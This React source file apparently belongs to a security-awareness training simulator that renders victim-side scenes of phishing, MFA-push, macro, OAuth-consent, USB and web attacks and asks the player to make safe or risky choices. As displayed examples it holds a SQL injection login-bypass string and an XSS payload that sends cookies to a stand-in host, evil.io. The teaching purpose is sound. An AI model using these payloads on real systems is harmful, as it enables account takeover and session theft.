"use client";

import {
  Mail,
  Lock,
  Smartphone,
  FileText,
  KeyRound,
  MessageSquare,
  Wifi,
  Usb,
  Globe,
  Code2,
  MonitorSmartphone,
  CheckCircle2,
  AlertTriangle,
  MousePointerClick,
  ShieldAlert,
} from "lucide-react";
import type { PacketStep } from "@/lib/killchains";
import type { PhaseMeta, SceneKind, VictimChoice } from "@/lib/phases";

const SCENE_LABEL: Record<SceneKind, string> = {
  "attacker-desk": "ATTACKER WORKSTATION",
  email: "VICTIM INBOX — Outlook-style client",
  "browser-idp": "VICTIM BROWSER — sign-in page",
  "phone-mfa": "VICTIM PHONE — authenticator push",
  "word-macro": "VICTIM DESKTOP — Microsoft Word",
  "oauth-consent": "VICTIM BROWSER — OAuth consent screen",
  "game-chat": "VICTIM DEVICE — game chat DM",
  "wifi-portal": "VICTIM DEVICE — Wi-Fi captive portal",
  "usb-desktop": "VICTIM DESKTOP — USB inserted",
  webapp: "WEB APP — login form",
  "browser-xss": "VICTIM BROWSER — comment page",
  network: "NETWORK CAPTURE — packet view",
};

const SCENE_ICON: Record<SceneKind, typeof Mail> = {
  "attacker-desk": MonitorSmartphone,
  email: Mail,
  "browser-idp": Lock,
  "phone-mfa": Smartphone,
  "word-macro": FileText,
  "oauth-consent": KeyRound,
  "game-chat": MessageSquare,
  "wifi-portal": Wifi,
  "usb-desktop": Usb,
  webapp: Code2,
  "browser-xss": Globe,
  network: Globe,
};

function SceneBody({ scene, step, playing = true }: { scene: SceneKind; step: PacketStep; playing?: boolean }) {
  const artifact = (
    <pre className="rounded-lg bg-slate-950/90 border border-slate-800 p-2.5 text-[10.5px] font-mono text-slate-300 whitespace-pre-wrap leading-relaxed">
      {step.artifactBody}
    </pre>
  );

  switch (scene) {
    case "email":
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-slate-700 bg-slate-900 overflow-hidden">
            <div className="flex items-center gap-2 px-3 py-1.5 bg-slate-800 text-[10px] text-slate-300">
              <Mail className="h-3 w-3 text-cyan-300" /> Inbox (1 new) — sender display name looks official…
            </div>
            <div className="p-3 space-y-1.5">
              <p className="text-xs font-semibold text-slate-100">{step.title.replace(/^\d+\.\s*/, "")}</p>
              <p className="text-[11px] text-slate-400 leading-relaxed">{step.narration}</p>
              <span className="inline-flex items-center gap-1 mt-1 px-2.5 py-1 rounded bg-cyan-600 text-white text-[11px] font-semibold">
                <MousePointerClick className="h-3 w-3" /> Action button in email
              </span>
            </div>
          </div>
          {artifact}
        </div>
      );
    case "browser-idp":
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-slate-700 bg-slate-900 overflow-hidden">
            <div className="flex items-center gap-2 px-2.5 py-1.5 bg-slate-800">
              <Lock className="h-3 w-3 text-emerald-400" />
              <span className="font-mono text-[10px] text-slate-200 truncate">
                https://login — check the registrable domain, not the padlock
              </span>
            </div>
            <div className="p-3 space-y-2 bg-slate-950/60">
              <p className="text-xs font-semibold text-slate-100 text-center">{step.artifactTitle}</p>
              <div className="space-y-1.5 max-w-[260px] mx-auto">
                <div className="rounded border border-slate-700 bg-slate-900 px-2.5 py-1.5 text-[11px] text-slate-500">Work email</div>
                <div className="rounded border border-slate-700 bg-slate-900 px-2.5 py-1.5 text-[11px] text-slate-500">Password / MFA code</div>
                <div className="rounded bg-cyan-600 text-center text-white text-[11px] font-semibold py-1.5">Sign in</div>
              </div>
            </div>
          </div>
          {artifact}
        </div>
      );
    case "phone-mfa":
      return (
        <div className="space-y-2">
          <div
            className="mx-auto w-[190px] rounded-[22px] border-2 border-slate-600 bg-slate-950 p-2.5 animate-phone-buzz"
            style={{ animationPlayState: playing ? "running" : "paused" }}
          >
            <div className="rounded-[16px] bg-slate-900 p-3 space-y-2 text-center">
              <Smartphone className="h-5 w-5 mx-auto text-cyan-300" />
              <p className="text-[11px] font-semibold text-slate-100">Approve sign-in?</p>
              <p className="text-[10px] text-slate-400 leading-snug">Unknown location • this push was NOT requested by you</p>
              <div className="grid grid-cols-2 gap-1.5 pt-1">
                <span className="rounded bg-emerald-600 text-white text-[11px] font-semibold py-1.5">Approve</span>
                <span className="rounded bg-rose-600 text-white text-[11px] font-semibold py-1.5">Deny</span>
              </div>
            </div>
          </div>
          {artifact}
        </div>
      );
    case "word-macro":
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-slate-700 bg-slate-900 overflow-hidden">
            <div className="flex items-center gap-2 px-3 py-1.5 bg-slate-800 text-[10px] text-slate-300">
              <FileText className="h-3 w-3 text-blue-300" /> Document.docx — Protected View
            </div>
            <div className="flex items-center justify-between gap-2 px-3 py-2 bg-amber-500/15 border-y border-amber-500/30">
              <span className="text-[11px] text-amber-200">This file came from the internet. Macros are blocked.</span>
              <span className="shrink-0 rounded bg-amber-500 text-slate-950 text-[10px] font-bold px-2 py-1">Enable Content</span>
            </div>
            <p className="p-3 text-[11px] text-slate-400 leading-relaxed">{step.narration}</p>
          </div>
          {artifact}
        </div>
      );
    case "oauth-consent":
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-slate-700 bg-slate-900 p-3.5 space-y-2">
            <p className="text-xs font-semibold text-slate-100 flex items-center gap-1.5">
              <KeyRound className="h-3.5 w-3.5 text-violet-300" /> Permissions requested — real Microsoft screen
            </p>
            <ul className="text-[11px] text-slate-300 space-y-1 list-disc list-inside">
              <li>Read, send &amp; delete your mail</li>
              <li>Access all your files (OneDrive/SharePoint)</li>
              <li>Stay signed in offline (refresh token)</li>
            </ul>
            <div className="flex gap-1.5 pt-1">
              <span className="rounded bg-slate-700 text-slate-200 text-[11px] px-2.5 py-1.5">Decline</span>
              <span className="rounded bg-blue-600 text-white text-[11px] font-semibold px-2.5 py-1.5">Accept</span>
            </div>
          </div>
          {artifact}
        </div>
      );
    case "game-chat":
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-slate-700 bg-slate-900 p-3 space-y-2">
            <div className="flex items-center gap-2 text-[10px] text-slate-400">
              <MessageSquare className="h-3 w-3 text-cyan-300" /> Direct message — stranger account • External badge
            </div>
            <div className="rounded-xl rounded-bl-sm bg-slate-800 p-2.5 text-[11.5px] text-slate-200 max-w-[85%]">
              {step.artifactBody.split("\n").slice(-1)[0]?.replace(/^MESSAGE:\s*/, "") || step.narration}
            </div>
          </div>
          {artifact}
        </div>
      );
    case "wifi-portal":
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-slate-700 bg-slate-900 p-4 text-center space-y-2">
            <Wifi className="h-6 w-6 mx-auto text-cyan-300" />
            <p className="text-xs font-semibold text-slate-100">Sign in to unlock Free Wi-Fi</p>
            <p className="text-[11px] text-slate-400">Enter your work email &amp; password to continue browsing.</p>
            <div className="flex justify-center gap-1.5">
              <span className="rounded bg-rose-600 text-white text-[11px] font-semibold px-3 py-1.5">Sign in with Microsoft</span>
            </div>
          </div>
          {artifact}
        </div>
      );
    case "usb-desktop":
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-slate-700 bg-slate-900 p-3.5 space-y-2">
            <div className="flex items-center gap-2 text-[11px] text-slate-300">
              <Usb className="h-4 w-4 text-amber-300" /> USB device connected — unknown HID keyboard detected
            </div>
            <div className="grid grid-cols-3 gap-1.5 text-center">
              {["Eject", "Open files", "Run setup"].map((x) => (
                <span key={x} className="rounded bg-slate-800 border border-slate-700 text-[10px] text-slate-400 py-2">{x}</span>
              ))}
            </div>
            <p className="text-[10px] text-amber-300 flex items-center gap-1">
              <ShieldAlert className="h-3 w-3" /> A keyboard that types by itself is never storage.
            </p>
          </div>
          {artifact}
        </div>
      );
    case "webapp":
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-slate-700 bg-slate-900 overflow-hidden">
            <div className="flex items-center gap-2 px-2.5 py-1.5 bg-slate-800">
              <Lock className="h-3 w-3 text-emerald-400" />
              <span className="font-mono text-[10px] text-slate-200">POST /login — watch the username field become SQL</span>
            </div>
            <div className="p-3 space-y-1.5 bg-slate-950/60">
              <div className="rounded border border-rose-500/50 bg-rose-950/30 px-2.5 py-1.5 font-mono text-[10.5px] text-rose-200 break-all">
                admin&apos; OR &apos;1&apos;=&apos;1&apos; --
              </div>
              <p className="text-[11px] text-slate-400">{step.narration}</p>
            </div>
          </div>
          {artifact}
        </div>
      );
    case "browser-xss":
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-slate-700 bg-slate-900 p-3 space-y-2">
            <p className="text-[11px] text-slate-300">Support ticket comment — rendered for every viewer:</p>
            <p className="font-mono text-[10.5px] text-rose-300 bg-rose-950/30 border border-rose-500/30 rounded p-2 break-all">
              &lt;img src=x onerror=&quot;fetch(&apos;https://evil.io/?c=&apos;+document.cookie)&quot;&gt;
            </p>
            <p className="text-[11px] text-slate-400">{step.narration}</p>
          </div>
          {artifact}
        </div>
      );
    case "network":
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-slate-700 bg-black p-3 font-mono text-[10.5px] text-cyan-200 space-y-1">
            <p className="text-slate-400"># live packet view — this phase on the wire</p>
            <p>{step.packetLabel} • {step.protocol}</p>
            <p className="text-slate-300">{step.artifactTitle}</p>
          </div>
          {artifact}
        </div>
      );
    case "attacker-desk":
    default:
      return (
        <div className="space-y-2">
          <div className="rounded-lg border border-rose-900/60 bg-rose-950/20 p-3.5 space-y-1.5">
            <p className="text-[11px] font-semibold text-rose-200 flex items-center gap-1.5">
              <MonitorSmartphone className="h-3.5 w-3.5" /> Off-network attacker preparation
            </p>
            <p className="text-[11px] text-slate-300 leading-relaxed">{step.narration}</p>
          </div>
          {artifact}
        </div>
      );
  }
}

export function VictimScene({
  meta,
  step,
  chosen,
  onChoice,
  playing = true,
}: {
  meta: PhaseMeta;
  step: PacketStep;
  chosen: VictimChoice | null;
  onChoice: (c: VictimChoice) => void;
  playing?: boolean;
}) {
  const Icon = SCENE_ICON[meta.scene];
  return (
    <div className="rounded-xl border border-slate-800 bg-slate-900/80 overflow-hidden flex flex-col h-full">
      <div className="flex flex-wrap items-center gap-2 px-3.5 py-2 border-b border-slate-800 bg-slate-950/70">
        <Icon className="h-3.5 w-3.5 text-cyan-300" />
        <span className="text-[10px] font-mono font-bold tracking-wider text-slate-200">
          {SCENE_LABEL[meta.scene]}
        </span>
        <span className="ml-auto text-[10px] font-mono text-slate-500">{meta.tactic}</span>
      </div>

      <div className="p-3.5 space-y-3 flex-1">
        <SceneBody scene={meta.scene} step={step} playing={playing} />

        {meta.victimChoices && !chosen && (
          <div className="rounded-lg border border-amber-500/40 bg-amber-950/20 p-3 space-y-2">
            <p className="text-[11px] font-bold text-amber-200 flex items-center gap-1.5">
              <MousePointerClick className="h-3.5 w-3.5" /> YOUR MOVE — the victim decides here. Play is paused.
            </p>
            <div className="grid grid-cols-1 sm:grid-cols-2 gap-2">
              {meta.victimChoices.map((c) => (
                <button
                  key={c.id}
                  type="button"
                  onClick={() => onChoice(c)}
                  className={`rounded-lg px-3 py-2 text-[11.5px] font-semibold text-left cursor-pointer border transition-colors ${
                    c.safe
                      ? "bg-emerald-600/15 border-emerald-500/50 text-emerald-100 hover:bg-emerald-600/30"
                      : "bg-rose-600/15 border-rose-500/50 text-rose-100 hover:bg-rose-600/30"
                  }`}
                >
                  {c.label}
                </button>
              ))}
            </div>
          </div>
        )}

        {meta.victimChoices && chosen && (
          <div
            className={`rounded-lg border p-3 text-[11.5px] leading-relaxed flex gap-2 ${
              chosen.safe
                ? "border-emerald-500/50 bg-emerald-950/25 text-emerald-100"
                : "border-rose-500/50 bg-rose-950/25 text-rose-100"
            }`}
          >
            {chosen.safe ? (
              <CheckCircle2 className="h-4 w-4 shrink-0 text-emerald-300 mt-0.5" />
            ) : (
              <AlertTriangle className="h-4 w-4 shrink-0 text-rose-300 mt-0.5" />
            )}
            <span>
              <strong>{chosen.safe ? "Safe choice — attack stopped here. " : "Risky choice — attack proceeds. "}</strong>
              {chosen.feedback}
            </span>
          </div>
        )}
      </div>
    </div>
  );
}
